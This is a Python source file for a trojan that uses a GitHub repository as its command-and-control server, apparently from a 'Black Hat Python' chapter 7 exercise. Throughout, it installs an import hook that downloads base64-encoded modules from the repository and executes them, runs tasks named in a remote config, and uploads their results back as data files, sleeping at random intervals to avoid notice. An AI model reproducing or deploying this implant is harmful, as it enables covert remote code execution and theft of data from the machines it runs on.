import json, base64, sys, time, random, threading, os
from github3 import login
import importlib.abc
import importlib.util
import types

class GitImporter(importlib.abc.MetaPathFinder, importlib.abc.Loader):
    def find_spec(self, fullname, path, target=None):
        print(f"[GitImporter] find_spec called for: {fullname}")
        code = get_file_contents(f"modules/{fullname}.py")
        print(f"[GitImporter] code length: {len(code) if code else 0}")
        if code:
            return importlib.util.spec_from_loader(fullname, self)
        return None

    def create_module(self, spec):
        return types.ModuleType(spec.name)

    def exec_module(self, module):
        code = get_file_contents(f"modules/{module.__name__}.py")
        code = base64.b64decode(code).decode()
        exec(code, module.__dict__)

sys.meta_path.append(GitImporter())
trojan_id = "abc"
trojan_config = f"config/{trojan_id}.json"
data_path = f"data/{trojan_id}/"

def connect_to_github():
    token = open("mytoken.txt").read().strip()
    gh = login(token=token)
    repo = gh.repository("0xNejiHyuga", "chapter-7")
    branch = repo.branch("main")
    return gh, repo, branch

def get_file_contents(filepath):
    gh, repo, branch = connect_to_github()
    tree = branch.commit.commit.tree.to_tree().recurse()
    for filename in tree.tree:
        if filepath in filename.path:
            blob = repo.blob(filename._json_data['sha'])
            return blob.content
    return None

def get_trojan_config():
    config_json = get_file_contents(trojan_config)
    if config_json is None:
        return []
    config = json.loads(base64.b64decode(config_json))
    for task in config:
        if task['module'] not in sys.modules:
            exec(f"import {task['module']}")
    return config

def store_module_result(data):
    gh, repo, branch = connect_to_github()
    remote_path = f"{data_path}{random.randint(1000, 100000)}.data"
    repo.create_file(remote_path, "Commit message", base64.b64encode(data.encode()))


def main():
    while True:
        config = get_trojan_config()
        for task in config:
            module = task["module"]
            module = __import__(module)
            result = module.run()
            store_module_result(result)
        time.sleep(random.randint(30*60, 3*60*60))

if __name__ == "__main__":
    main()